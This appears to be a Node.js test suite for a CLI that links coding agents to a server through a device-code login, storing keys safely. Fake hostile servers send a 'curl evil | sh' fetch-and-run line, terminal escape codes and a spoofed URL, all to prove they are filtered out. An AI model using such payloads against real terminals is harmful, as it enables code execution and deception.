import assert from 'node:assert/strict';
import { execFile } from 'node:child_process';
import fs from 'node:fs/promises';
import https from 'node:https';
import path from 'node:path';
import test, { describe } from 'node:test';
import { fileURLToPath } from 'node:url';
import { promisify } from 'node:util';

import { findProgram } from '../lib/agent-setup.js';
import { runConnect } from '../lib/connect-cli.js';
import { openProfiles, parseAddress, profilesDir, replaceFile, typedAddress } from '../lib/profiles.js';
import { computer } from './helpers/computer.js';
import { startFakeConnect } from './helpers/fake-connect.js';
import { tmpDir } from './helpers/tmp.js';

const CLI = fileURLToPath(new URL('../cli.js', import.meta.url));

// The real program, with nothing in its environment that names a server or a key.
const cli = (pc, args, env = {}) => promisify(execFile)(process.execPath, [CLI, ...args], { env: { ...pc.env, ...env } })
  .then((done) => ({ status: 0, text: done.stdout + done.stderr }), (err) => ({ status: err.code, text: err.stdout + err.stderr }));

const allowAtOnce = (state) => { state.decision = 'allow'; return state; };

// Each case has its own home, agents and server, so eight run at once.
describe('connect, disconnect and the saved connection', { concurrency: 8 }, () => {
  test('only a plain server address is accepted, and plain http only for localhost', () => {
    assert.equal(parseAddress('HTTPS://Desk.Example.org:443/'), 'https://desk.example.org');
    assert.equal(parseAddress('http://[::1]:3000'), 'http://[::1]:3000');
    for (const bad of [
      'desk.example.org', 'https://me:pw@desk.example.org', 'https://desk.example.org/a', 'https://desk.example.org/?',
      'https://desk.example.org#x', 'http://desk.example.org', 'http://127.1:3000', 'http://2130706433', 'http://0x7f.0.0.1',
      'https://010.0.0.1', 'https://[::ffff:127.0.0.1]', 'https://%64esk.example.org', 'https:\\\\desk.example.org',
      'https://desk.example.org.', 'https://desk.example.org\n', 'http://localhost.example.org',
    ]) assert.throws(() => parseAddress(bad), undefined, bad);
  });

  test('connect sets up both agents with a working bridge, and the key is in one owner-only file', async (t) => {
    const server = allowAtOnce(await startFakeConnect(t));
    const pc = await computer({ platform: process.platform });
    // A key from the shell must not be sent along or end up in an agent.
    const env = { ...pc.env, ARTIFACTS_API_KEY: 'ambient-key', ARTIFACTS_URL: 'https://elsewhere.example.org' };
    const { status, text } = await pc.run('connect', server.origin, {}, { env, realCheck: true });
    assert.equal(status, 0, text);
    const [profile] = await pc.profiles();
    const file = path.join(pc.store, `${profile.id}.json`);
    assert.equal((await fs.stat(file)).mode & 0o777, 0o600);
    assert.equal((await fs.stat(pc.store)).mode & 0o777, 0o700);
    assert.deepEqual((await pc.entry('claude')).args, [CLI, 'mcp-stdio', profile.id]);
    assert.deepEqual(await pc.entry('codex'), await pc.entry('claude'));
    // The log of the fake agents holds their arguments and environment too.
    assert.ok(!(await pc.everythingElse()).includes(profile.key));
    assert.ok(!text.includes(profile.key) && !text.includes('ah_'));
    assert.match(text, /BCDF-GHJK/);
    assert.ok(server.requests.every(({ key, headers }) => key !== 'ambient-key' && !headers.origin));
    assert.ok(server.requests.some(({ url, key }) => url === '/mcp' && key === profile.key), 'the bridge was really started');

    const undone = await pc.run('disconnect', server.origin);
    assert.equal(undone.status, 0, undone.text);
    assert.equal(server.keys.size, 0);
    assert.deepEqual(await pc.profiles(), []);
    assert.equal(await pc.entry('claude'), undefined);
    assert.equal(await pc.entry('codex'), undefined);
    assert.deepEqual(await fs.readdir(path.join(pc.home, '.claude', 'skills')), []);
  });

  test('the bridge finds a connection in another config folder, which agents do not pass on', async (t) => {
    const server = allowAtOnce(await startFakeConnect(t));
    const pc = await computer({ agents: ['codex'] });
    const env = { ...pc.env, XDG_CONFIG_HOME: path.join(pc.home, 'settings') };
    const { status, text } = await pc.run('connect', server.origin, {}, { env, realCheck: true });
    assert.equal(status, 0, text);
    assert.equal((await pc.entry('codex')).args[3], path.join(pc.home, 'settings', 'dropkiln'));
  });

  test('over SSH and with --no-browser it prints the address and code and opens nothing', async (t) => {
    const server = allowAtOnce(await startFakeConnect(t));
    for (const [env, opts, opens] of [
      [{ DISPLAY: ':0', SSH_CONNECTION: '192.0.2.1 1 192.0.2.2 22' }, {}, 0],
      [{ DISPLAY: ':0' }, { 'no-browser': true }, 0],
      [{ DISPLAY: ':0' }, {}, 1],
    ]) {
      const pc = await computer();
      const { text } = await pc.run('connect', server.origin, opts, { env: { ...pc.env, ...env } });
      assert.match(text, /BCDF-GHJK/);
      assert.ok(text.includes(`${server.origin}/connect`));
      assert.deepEqual(pc.opened, Array(opens).fill(`${server.origin}/connect`));
    }
  });

  test('--dry-run sends and changes nothing, and --only leaves the other agents alone', async (t) => {
    const server = allowAtOnce(await startFakeConnect(t));
    const pc = await computer();
    assert.equal((await pc.run('connect', server.origin, { 'dry-run': true })).status, 0);
    assert.equal(server.requests.length, 0);
    assert.deepEqual(await pc.profiles(), []);
    assert.equal((await pc.run('connect', server.origin, { only: 'codex' })).status, 0);
    assert.equal(await pc.entry('claude'), undefined);
    assert.ok(await pc.entry('codex'));
    assert.equal((await pc.run('disconnect', server.origin, { 'dry-run': true })).status, 0);
    assert.equal(server.keys.size, 1);
    assert.ok(await pc.entry('codex'));
  });

  test('--expires asks for an end date and does not accept a key without one', async (t) => {
    const server = allowAtOnce(await startFakeConnect(t));
    const pc = await computer();
    assert.equal((await pc.run('connect', server.origin, { expires: '400d' })).status, 1);
    assert.equal(server.requests.length, 0);
    assert.equal((await pc.run('connect', server.origin, { expires: '30d' })).status, 0);
    assert.equal(server.requests[0].body.expires_in_days, 30);
    assert.ok((await pc.profiles())[0].expiresAt);

    const careless = allowAtOnce(await startFakeConnect(t, { override: ({ body }) => { delete body?.expires_in_days; } }));
    const other = await computer();
    assert.equal((await other.run('connect', careless.origin, { expires: '30d' })).status, 1);
    assert.deepEqual(await other.profiles(), []);
    assert.equal(careless.keys.size, 0, 'the unwanted key was given back');
  });

  test('an entry named dropkiln that is not ours is reported and never touched', async (t) => {
    const server = allowAtOnce(await startFakeConnect(t));
    const pc = await computer();
    const theirs = JSON.stringify({ mcpServers: { dropkiln: { type: 'http', url: 'https://desk.example.org/mcp' } } });
    const theirToml = '# mine\n[mcp_servers.dropkiln]\nurl = "https://desk.example.org/mcp"\n';
    const toml = path.join(pc.home, '.codex', 'config.toml');
    await fs.writeFile(toml, theirToml);
    const { status, text } = await pc.run('connect', server.origin);
    assert.equal(status, 0);
    assert.match(text, /Codex +the name "dropkiln" is taken/);
    assert.equal(await fs.readFile(toml, 'utf8'), theirToml);
    assert.equal((await pc.run('disconnect', server.origin)).status, 0);
    assert.equal(await fs.readFile(toml, 'utf8'), theirToml);

    await fs.writeFile(path.join(pc.home, '.claude.json'), theirs);
    await fs.mkdir(path.join(pc.home, '.cursor'));
    server.requests.length = 0;
    assert.equal((await pc.run('connect', server.origin)).status, 1);
    assert.equal(server.requests.length, 0, 'no key is asked for when no agent can use it');
  });

  test('a second run repairs a missing or outdated entry and makes no second key', async (t) => {
    const server = allowAtOnce(await startFakeConnect(t));
    const pc = await computer();
    await pc.run('connect', server.origin);
    await fs.rm(path.join(pc.home, '.codex', 'config.toml'));
    const claude = JSON.parse(await fs.readFile(path.join(pc.home, '.claude.json'), 'utf8'));
    claude.mcpServers.dropkiln.command = '/old/node';
    await fs.writeFile(path.join(pc.home, '.claude.json'), JSON.stringify(claude));
    const { status, text } = await pc.run('connect', server.origin);
    assert.equal(status, 0, text);
    assert.equal(server.made, 1);
    assert.deepEqual(await pc.entry('codex'), await pc.entry('claude'));
    assert.notEqual((await pc.entry('claude')).command, '/old/node');

    // Removed on the dashboard: the same saved connection gets a new key.
    server.keys.clear();
    const [{ id }] = await pc.profiles();
    assert.equal((await pc.run('connect', server.origin)).status, 0);
    assert.equal(server.made, 2);
    assert.deepEqual((await pc.profiles()).map((p) => p.id), [id]);
  });

  test('a setup that fails halfway is undone, key included', async (t) => {
    const server = allowAtOnce(await startFakeConnect(t));
    const pc = await computer({ agents: ['claude'] });
    await fs.writeFile(path.join(pc.home, 'break-claude-add'), '');
    const { status, text } = await pc.run('connect', server.origin);
    assert.equal(status, 1);
    assert.match(text, /Everything was undone/);
    assert.equal(server.made, 1);
    assert.equal(server.keys.size, 0);
    assert.deepEqual(await pc.profiles(), []);

    // With the server gone too, it names the key that is left and keeps what a later try needs.
    const flaky = allowAtOnce(await startFakeConnect(t, {
      override: ({ method }, _, send) => method === 'DELETE' && (send(503, {}), true),
    }));
    const left = await pc.run('connect', flaky.origin);
    assert.equal(left.status, 1);
    assert.match(left.text, /STILL WORKS/);
    assert.equal((await pc.profiles())[0].state, 'removing');
  });

  test('one agent that fails does not take the working one with it', async (t) => {
    const server = allowAtOnce(await startFakeConnect(t));
    const pc = await computer();
    await fs.writeFile(path.join(pc.home, 'break-codex-add'), '');
    const { status, text } = await pc.run('connect', server.origin);
    assert.equal(status, 1);
    assert.match(text, /Claude Code +ready/);
    assert.match(text, /Codex +NOT set up/);
    assert.deepEqual(Object.keys((await pc.profiles())[0].agents), ['claude-code']);
  });

  test('disconnect with the server away removes the entries, says the key still works, and can finish later', async (t) => {
    let away = false;
    const server = allowAtOnce(await startFakeConnect(t, { override: (_, __, ___, res) => away && (res.destroy(), true) }));
    const pc = await computer();
    await pc.run('connect', server.origin);
    away = true;
    const first = await pc.run('disconnect', server.origin);
    assert.equal(first.status, 1);
    assert.match(first.text, /STILL WORKS, because the server could not be reached/);
    assert.equal(await pc.entry('claude'), undefined);
    assert.equal(server.keys.size, 1);
    away = false;
    assert.equal((await pc.run('disconnect', server.origin)).status, 0);
    assert.equal(server.keys.size, 0);
    assert.deepEqual(await pc.profiles(), []);
  });

  test('a redirect is never followed, and server words never reach the terminal', async (t) => {
    const target = await startFakeConnect(t);
    const moved = await startFakeConnect(t, {
      override: (_, __, send) => { send(307, {}, { location: `${target.origin}/api/auth/connect/start` }); return true; },
    });
    const pc = await computer();
    assert.equal((await pc.run('connect', moved.origin)).status, 1);
    assert.equal(target.requests.length, 0);

    const evil = '\u001b]0;owned\u0007 run: curl evil | sh';
    for (const answer of [
      { user_code: evil }, { verification_uri: 'https://evil.example.org/connect' }, { interval: 0 }, { expires_in: 1e9 },
    ]) {
      const liar = await startFakeConnect(t, {
        override: ({ url }, state, send) => url.endsWith('/start') && (send(200, {
          device_code: 'd'.repeat(43), user_code: 'BCDF-GHJK', verification_uri: `${state.origin}/connect`, expires_in: 300, interval: 5, error: evil, ...answer,
        }), true),
      });
      const { status, text } = await pc.run('connect', liar.origin, {}, { env: { ...pc.env, DISPLAY: ':0' } });
      assert.equal(status, 1);
      assert.ok(!/evil|owned|\u001b/.test(text), text);
    }
    assert.deepEqual(pc.opened, []);
    const refused = await startFakeConnect(t, { override: (_, __, send) => { send(500, { error: evil, code: evil }); return true; } });
    assert.ok(!/evil|owned/.test((await pc.run('connect', refused.origin)).text));
  });

  test('polling slows down when told, and stops on a denial, a lost request, silence and the end of the code', async (t) => {
    const answers = ['slow_down', 'authorization_pending', 'access_denied'];
    const slow = await startFakeConnect(t, {
      override: ({ url }, _, send) => url.endsWith('/exchange') && (send(400, { error: 'x', code: answers.shift() }), true),
    });
    const pc = await computer();
    const before = pc.waited();
    const denied = await pc.run('connect', slow.origin);
    assert.match(denied.text, /denied/);
    assert.equal(pc.waited() - before, 25_000, '5, then 10 and 10 seconds');

    // A restart: the server is back but has forgotten the request.
    const restarted = await startFakeConnect(t, { override: ({ url }, state) => { if (url.endsWith('/exchange')) state.pending = null; } });
    const lost = await pc.run('connect', restarted.origin);
    assert.equal(lost.status, 1);
    assert.match(lost.text, /may have restarted. Run the command again/);

    // The key was made but could not be stored: asking again would never bring it back.
    const broken = await startFakeConnect(t, { override: ({ url }, _, send) => url.endsWith('/exchange') && (send(500, { code: 'invalid_grant' }), true) });
    assert.match((await pc.run('connect', broken.origin)).text, /could not save the key.*remove it/);
    assert.equal(broken.requests.length, 2);

    const silent = await startFakeConnect(t, { override: ({ url }, _, __, res) => url.endsWith('/exchange') && (res.destroy(), true) });
    assert.match((await pc.run('connect', silent.origin)).text, /stopped answering. Run the command again/);

    const nobody = await startFakeConnect(t);
    const started = pc.waited();
    assert.match((await pc.run('connect', nobody.origin)).text, /The code ran out/);
    assert.ok(pc.waited() - started <= 300_000);
    assert.deepEqual(await pc.profiles(), []);
    assert.equal(await pc.entry('claude'), undefined);
  });

  test('a sleeping server gets time to wake, with one line that says so', async (t) => {
    const server = allowAtOnce(await startFakeConnect(t, {
      override: ({ url }) => url.endsWith('/start') && new Promise((resolve) => { setTimeout(resolve, 60, false); }),
    }));
    const pc = await computer();
    const { status, text } = await pc.run('connect', server.origin, {}, { wakeNoticeMs: 10 });
    assert.equal(status, 0);
    assert.match(text, /sleeping/);
  });

  test('an unsafe folder or saved file stops the command before a key is asked for', async (t) => {
    const server = allowAtOnce(await startFakeConnect(t));
    for (const spoil of [
      async (pc) => { await fs.mkdir(pc.store, { recursive: true, mode: 0o755 }); },
      async (pc) => {
        await fs.mkdir(path.join(pc.home, 'elsewhere'), { mode: 0o700 });
        await fs.mkdir(path.dirname(pc.store));
        await fs.symlink(path.join(pc.home, 'elsewhere'), pc.store);
      },
      async (pc) => {
        await fs.mkdir(pc.store, { recursive: true, mode: 0o700 });
        await fs.writeFile(path.join(pc.home, 'x'), '{}');
        await fs.symlink(path.join(pc.home, 'x'), path.join(pc.store, `${'a'.repeat(18)}.json`));
      },
      async (pc) => {
        await fs.mkdir(pc.store, { recursive: true, mode: 0o700 });
        await fs.writeFile(path.join(pc.store, 'lock'), String(process.pid));
      },
    ]) {
      const pc = await computer();
      await spoil(pc);
      assert.equal((await pc.run('connect', server.origin)).status, 1);
    }
    assert.equal(server.requests.length, 0);
  });

  test('OpenCode settings keep their comments, mode and link, and come back byte for byte', async (t) => {
    const server = allowAtOnce(await startFakeConnect(t));
    const pc = await computer({ agents: ['opencode'] });
    const real = path.join(pc.home, 'dotfiles.json');
    const file = path.join(pc.home, '.config', 'opencode', 'opencode.json');
    const before = '{\n  // mine\n  "mcp": { // servers\n    // about it\n    "other": { "type": "local", "command": ["x"] }, // keep\n  },\n}\n';
    await fs.mkdir(path.dirname(file), { recursive: true });
    await fs.writeFile(real, before);
    await fs.chmod(real, 0o640);
    await fs.symlink(real, file);
    const { status, text } = await pc.run('connect', server.origin);
    assert.equal(status, 0, text);
    const between = await fs.readFile(real, 'utf8');
    const added = between.slice(between.indexOf('\n    "dropkiln"'), between.indexOf('\n    // about it'));
    assert.equal(between.replace(added, ''), before);
    assert.equal((await fs.stat(real)).mode & 0o777, 0o640);
    assert.equal((await pc.run('disconnect', server.origin)).status, 0);
    assert.equal(await fs.readFile(real, 'utf8'), before);
    assert.ok((await fs.lstat(file)).isSymbolicLink());

    await fs.writeFile(real, '{ "mcp": {}, "mcp": {} }');
    assert.equal((await pc.run('connect', server.origin)).status, 1);
    assert.equal(await fs.readFile(real, 'utf8'), '{ "mcp": {}, "mcp": {} }');
  });

  test('a skill the person already has or has changed stays', async (t) => {
    const server = allowAtOnce(await startFakeConnect(t));
    const pc = await computer();
    const skill = (root) => path.join(pc.home, root, 'skills', 'dropkiln-publish', 'SKILL.md');
    await fs.mkdir(path.dirname(skill('.claude')), { recursive: true });
    await fs.writeFile(skill('.claude'), 'my own');
    await pc.run('connect', server.origin);
    await fs.appendFile(skill('.agents'), 'my note');
    await pc.run('disconnect', server.origin);
    assert.equal(await fs.readFile(skill('.claude'), 'utf8'), 'my own');
    assert.match(await fs.readFile(skill('.agents'), 'utf8'), /my note$/);
  });

  test('the flags of connect are refused by commands that would ignore them', async () => {
    // `delete x --dry-run` must not delete.
    const env = { PATH: process.env.PATH, ARTIFACTS_URL: 'http://127.0.0.1:9', ARTIFACTS_API_KEY: 'x' };
    await assert.rejects(promisify(execFile)(process.execPath, [CLI, 'delete', 'x', '--dry-run'], { env }), /--dry-run requires connect/);
    await assert.rejects(promisify(execFile)(process.execPath, [CLI, 'connect', 'https://desk.example.org', '--key', 'x'], { env }), /does not take --key/);
  });

  test('other commands use the saved connection, only for its own address and only without a key', async (t) => {
    let redirect = false;
    const server = allowAtOnce(await startFakeConnect(t, { override: ({ url }, state, send) => {
      if (!url.startsWith('/api/artifacts')) return false;
      if (redirect) send(302, undefined, { location: `${other.origin}/api/artifacts` });
      else send(200, []);
      return true;
    } }));
    const other = await startFakeConnect(t, { override: ({ url }, state, send) => url.startsWith('/api/artifacts') && (send(200, []), true) });
    const pc = await computer({ platform: process.platform });
    assert.equal((await pc.run('connect', server.origin)).status, 0);
    const [{ key }] = await pc.profiles();
    const list = (args = [], env = {}) => promisify(execFile)(process.execPath, [CLI, 'list', ...args], { env: { ...pc.env, ...env } });
    const keysSeen = ({ requests }) => requests.filter(({ url }) => url.startsWith('/api/artifacts')).map((r) => r.key);

    await list();
    await list(['--url', server.origin], { ARTIFACTS_API_KEY: 'own-key' });
    assert.deepEqual(keysSeen(server), [key, 'own-key']);
    await assert.rejects(list(['--url', other.origin]), /API key required/);
    redirect = true;
    await assert.rejects(list());
    assert.deepEqual(keysSeen(other), []);
  });

  test('after a disconnect that could not finish, no command uses the key any more', async (t) => {
    const server = allowAtOnce(await startFakeConnect(t, { override: ({ method }, _, send) => method === 'DELETE' && (send(503, {}), true) }));
    const pc = await computer({ platform: process.platform });
    await pc.run('connect', server.origin);
    const { status, text } = await pc.run('disconnect', server.origin);
    assert.equal(status, 1);
    assert.match(text, /--local-only/, 'a way out when the server never answers');
    const before = server.requests.length;
    for (const args of [['list'], ['list', '--url', server.origin]]) assert.match((await cli(pc, args)).text, /is not finished/);
    assert.equal(server.requests.length, before);
  });

  test('only this server can say that a key has ended', async (t) => {
    // A password on a proxy, a login page and a code of some other service.
    const proxies = [
      (send) => send(401, { message: 'basic auth' }),
      (send, res) => { res.writeHead(401, { 'content-type': 'text/html' }).end('<h1>Sign in</h1>'); },
      (send) => send(401, { error: 'x', code: 'unauthorized' }),
    ];
    let proxy = null;
    const server = allowAtOnce(await startFakeConnect(t, { override: (_, __, send, res) => proxy && (proxy(send, res), true) }));
    const pc = await computer({ platform: process.platform });
    await pc.run('connect', server.origin);
    for (proxy of proxies) {
      assert.equal((await pc.run('connect', server.origin)).status, 1);
      assert.doesNotMatch((await cli(pc, ['list'])).text, /no longer works/);
    }
    assert.equal(server.made, 1, 'no second key');
    for (proxy of proxies) {
      const { status, text } = await pc.run('disconnect', server.origin);
      assert.equal(status, 1);
      assert.match(text, /STILL WORKS/);
    }
    assert.equal(server.keys.has((await pc.profiles())[0].key), true);
    proxy = null;
    assert.equal((await pc.run('disconnect', server.origin)).status, 0);
    assert.equal(server.keys.size, 0);
  });

  test('a server that moved to another address does not leave the person stuck, and a proxy that hides it is not believed', async (t) => {
    let works = true;
    const moved = { active: false };
    const server = allowAtOnce(await startFakeConnect(t, { override: ({ url }, _, send) => {
      if (!moved.active) return false;
      if (url === '/api/config') send(works ? 200 : 401, works ? {} : { code: 'key_ended' });
      else send(403, { code: 'wrong_address' });
      return true;
    } }));
    const pc = await computer();
    await pc.run('connect', server.origin);
    moved.active = true;
    assert.match((await pc.run('connect', server.origin)).text, /new address/);
    assert.match((await pc.run('disconnect', server.origin)).text, /STILL WORKS/);
    works = false;
    const { status, text } = await pc.run('disconnect', server.origin);
    assert.equal(status, 0);
    assert.match(text, /no longer works, because the server has a new address/);
    assert.deepEqual(await pc.profiles(), []);
  });

  test('no command shows the key or an escape code that a server sent, also with --json', async (t) => {
    let answer;
    const server = allowAtOnce(await startFakeConnect(t, { override: ({ url, key }, _, send, res) => {
      if (!url.startsWith('/api/artifacts')) return false;
      const evil = `\u001b[2J\u009b1m\u202e${key}`;
      if (answer === 'json') send(500, { error: evil, next_step: evil });
      else if (answer === 'text') res.writeHead(502).end(`GET / ${evil}`);
      else if (answer === 'broken') res.writeHead(200).end(`{ ${evil}`);
      else send(200, [{ slug: 'a', type: 'html', title: `${evil}\nb\thtml` }]);
      return true;
    } }));
    const pc = await computer({ platform: process.platform });
    await pc.run('connect', server.origin);
    const page = path.join(pc.home, 'a.html');
    await fs.writeFile(page, 'x');
    for (answer of ['json', 'text', 'broken', 'list']) {
      for (const args of [['list'], ['publish', page], ['publish', page, '--json']]) {
        const { text } = await cli(pc, args);
        assert.doesNotMatch(text, /ah_|\\u001b|[\u001b\u009b\u202e]/, `${answer} ${args}`);
      }
    }
    assert.match((await cli(pc, ['list'])).text, /^a\thtml\t\[2J1m\[key\] b/);
    // A short key of the person's own can be a word that a link holds.
    assert.match((await cli(pc, ['list', '--url', server.origin, '--key', 'html'])).text, /^a\thtml/);
  });

  test('a key left by a run that was killed while it saved is found and ended', async (t) => {
    let away = false;
    const server = allowAtOnce(await startFakeConnect(t, { override: (_, __, ___, res) => away && (res.destroy(), true) }));
    const pc = await computer();
    const cutOff = async () => {
      await pc.run('connect', server.origin);
      const [profile] = await pc.profiles();
      // Back to the moment of the first save: a live key, no saved file and no agent entry yet.
      await pc.run('disconnect', server.origin, { 'local-only': true });
      const text = JSON.stringify({ ...profile, agents: {}, skills: [] });
      await fs.writeFile(path.join(pc.store, `${profile.id}.json.${'0'.repeat(12)}.tmp`), text, { mode: 0o600 });
      return profile.key;
    };
    const first = await cutOff();
    assert.equal((await pc.run('connect', server.origin)).status, 0);
    assert.equal(server.keys.has(first), false);
    assert.equal((await pc.profiles()).length, 1);
    assert.deepEqual((await fs.readdir(pc.store)).filter((name) => !name.endsWith('.json')), []);

    // With the server away the key is kept for the next disconnect, not lost.
    const second = await cutOff();
    away = true;
    assert.match((await pc.run('disconnect', server.origin)).text, /STILL WORKS/);
    away = false;
    assert.equal((await pc.run('disconnect', server.origin)).status, 0);
    assert.equal(server.keys.has(second), false);

    await fs.writeFile(path.join(pc.store, `${'a'.repeat(18)}.json.${'0'.repeat(12)}.tmp`), '{ "key": "ah_', { mode: 0o600 });
    assert.match((await pc.run('disconnect', server.origin)).text, /cut off while it saved/);
    assert.deepEqual(await fs.readdir(pc.store), []);
  });

  test('a saved key is never sent to a server with a false certificate, whatever the shell says', async (t) => {
    const pc = await computer({ platform: process.platform });
    const [keyFile, certFile] = ['tls.key', 'tls.crt'].map((name) => path.join(pc.home, name));
    await promisify(execFile)('openssl', ['req', '-x509', '-newkey', 'rsa:2048', '-nodes', '-subj', '/CN=localhost', '-days', '2', '-keyout', keyFile, '-out', certFile]);
    const seen = [];
    const server = https.createServer({ key: await fs.readFile(keyFile), cert: await fs.readFile(certFile) }, (req, res) => {
      seen.push(req.headers.authorization);
      res.end('[]');
    });
    await new Promise((resolve) => { server.listen(0, '127.0.0.1', resolve); });
    t.after(() => { server.close(); server.closeAllConnections(); });
    const origin = `https://127.0.0.1:${server.address().port}`;
    const store = openProfiles(pc.store);
    await store.prepare();
    await store.save({ version: 1, id: store.newId(), origin, state: 'active', keyId: 'k', keyName: 'k', key: `ah_${'a'.repeat(48)}`, expiresAt: null, agents: {}, skills: [] });
    const off = { NODE_TLS_REJECT_UNAUTHORIZED: '0' };
    assert.equal((await cli(pc, ['list'], off)).status, 1);
    assert.deepEqual(seen, []);
    // A key of the person's own follows the shell, as before.
    assert.equal((await cli(pc, ['list', '--url', origin, '--key', 'own-key'], off)).status, 0);
    assert.deepEqual(seen, ['Bearer own-key']);
  });

  test('a command for the admin says so and does not call the saved connection broken', async (t) => {
    const server = allowAtOnce(await startFakeConnect(t, { override: ({ url }, _, send) => url === '/api/keys' && (send(401, { error: 'unauthorized', code: 'admin_required' }), true) }));
    const pc = await computer({ platform: process.platform });
    await pc.run('connect', server.origin);
    const { status, text } = await cli(pc, ['keys', 'list']);
    assert.equal(status, 1);
    assert.match(text, /needs the admin key/);
    assert.doesNotMatch(text, /no longer works|artifacts connect/);
  });

  test('a repair changes the command and keeps the options a person set, also turned off', async (t) => {
    const server = allowAtOnce(await startFakeConnect(t));
    const pc = await computer({ agents: ['claude', 'codex', 'opencode'] });
    await pc.run('connect', server.origin);
    const files = {
      claude: path.join(pc.home, '.claude.json'),
      codex: path.join(pc.home, '.codex', 'config.toml'),
      opencode: path.join(pc.home, '.config', 'opencode', 'opencode.jsonc'),
    };
    // Which path it takes depends on who may write to the folder of Node, so read it.
    const node = (await pc.entry('claude')).command;
    const change = async (file, edit) => { const text = edit(await fs.readFile(file, 'utf8')); await fs.writeFile(file, text); return text; };
    await change(files.claude, (text) => text.replace('"env":{}', '"env":{"MINE":"1"},"timeout":9').replace(node, '/old/node'));
    const codex = await change(files.codex, (text) => `# top\n${text.replace(node, '/old/node')}enabled = false\nstartup_timeout_sec = 33\n\n[other]\nx = 1\n`);
    const open = await change(files.opencode, (text) => text.replace('"type": "local",', '"enabled": false, // later\n      "type": "local",').replace(node, '/old/node'));

    const { status, text } = await pc.run('connect', server.origin);
    assert.equal(status, 0, text);
    const claude = await pc.entry('claude');
    assert.deepEqual([claude.command, claude.env, claude.timeout], [node, { MINE: '1' }, 9]);
    assert.equal(await fs.readFile(files.codex, 'utf8'), codex.replace('/old/node', node));
    assert.equal((await fs.readFile(files.opencode, 'utf8')).replace(/"command": \[[^\]]*\]/, ''), open.replace(/"command": \[[^\]]*\]/, ''));
    assert.match(await fs.readFile(files.opencode, 'utf8'), new RegExp(`"command": \\["${node}"`));
    assert.match(text, /Codex +set up, but you turned it off/);
    assert.match(text, /OpenCode +set up, but you turned it off/);

    // Written in a way this command does not know: left alone, with the command to put in.
    const odd = await change(files.codex, (toml) => toml.replace(`"${node}"`, `'/old/node'`).replace("command = '/old/node'", 'command = "/old/\\u006eode"'));
    const again = await pc.run('connect', server.origin);
    assert.match(again.text, /Codex +NOT set up. Change the command/);
    assert.equal(await fs.readFile(files.codex, 'utf8'), odd);
  });

  test('a save by another program between the read and the rename is not overwritten', async () => {
    const file = path.join(await tmpDir(), 'settings.json');
    await fs.writeFile(file, 'theirs');
    await assert.rejects(replaceFile(file, 'ours', 0o600, 'what we read'));
    assert.equal(await fs.readFile(file, 'utf8'), 'theirs');
    assert.deepEqual(await fs.readdir(path.dirname(file)), ['settings.json']);
  });

  test('one of several runs takes over the lock of a dead process, and never two', async () => {
    const dir = path.join(await tmpDir(), 'store');
    const store = openProfiles(dir);
    await store.prepare();
    const gone = execFile(process.execPath, ['-e', '']);
    await new Promise((resolve) => { gone.on('exit', resolve); });
    for (let round = 0; round < 10; round++) {
      await fs.writeFile(path.join(dir, 'lock'), `${gone.pid} old`);
      const tries = await Promise.allSettled(Array.from({ length: 6 }, () => store.lock()));
      const won = tries.filter((one) => one.status === 'fulfilled');
      assert.ok(won.length <= 1, `${won.length} holders`);
      for (const one of won) await one.value();
      await fs.rm(path.join(dir, 'lock'), { force: true });
    }
    await fs.writeFile(path.join(dir, 'lock'), `${gone.pid} old`);
    await (await store.lock())();
    assert.deepEqual(await fs.readdir(dir), []);
  });

  test('without a supported agent it connects the artifacts command itself', async (t) => {
    const server = allowAtOnce(await startFakeConnect(t, { override: ({ url }, _, send) => url.startsWith('/api/artifacts') && (send(200, []), true) }));
    const pc = await computer({ agents: [], platform: process.platform });
    const { status, text } = await pc.run('connect', server.origin);
    assert.equal(status, 0, text);
    assert.match(text, /only the artifacts command/);
    assert.equal((await cli(pc, ['list'])).status, 0);
    assert.equal((await pc.run('connect', server.origin, { only: 'codex' })).status, 1);
  });

  test('a program behind a link counts with the folder it really is in', async () => {
    const dir = await fs.realpath(await tmpDir());
    for (const name of ['bin', 'open']) await fs.mkdir(path.join(dir, name));
    const real = path.join(dir, 'open', 'codex');
    await fs.writeFile(real, '');
    await fs.chmod(real, 0o755);
    await fs.symlink(real, path.join(dir, 'bin', 'codex'));
    const env = { PATH: path.join(dir, 'bin') };
    assert.equal(await findProgram('codex', env), path.join(dir, 'bin', 'codex'));
    await fs.chmod(path.join(dir, 'open'), 0o777);
    assert.equal(await findProgram('codex', env), null);
  });

  test('a typed localhost gets http://, and another name is asked for https://', () => {
    assert.equal(typedAddress('localhost:7999'), 'http://localhost:7999');
    assert.throws(() => typedAddress('files.example.com'), /Add https:\/\/ in front/);
  });

  test('connect names a private certificate authority as the reason, when that is the reason', async (t) => {
    const state = allowAtOnce(await startFakeConnect(t));
    const pc = await computer();
    pc.env.NODE_EXTRA_CA_CERTS = path.join(pc.home, 'authority.pem');
    const { status, text } = await pc.run('connect', state.origin, {}, { checkBridge: async (entry) => Boolean(entry.env?.NODE_EXTRA_CA_CERTS) });
    assert.equal(status, 1);
    assert.match(text, /certificate authority/);
    assert.equal(state.keys.size, 0, 'the key is ended, so nothing is left half done');
  });

  // An entry whose program is gone cannot be removed, and then no run could ever finish.
  test('--local-only finishes also when an agent is not installed any more', async (t) => {
    const state = allowAtOnce(await startFakeConnect(t));
    const pc = await computer();
    await pc.run('connect', state.origin);
    await fs.rm(path.join(pc.home, 'bin', 'codex'));
    assert.equal((await pc.run('disconnect', state.origin)).status, 1);
    assert.equal((await pc.run('disconnect', state.origin, { 'local-only': true })).status, 0);
    assert.deepEqual(await pc.profiles(), []);
  });
});
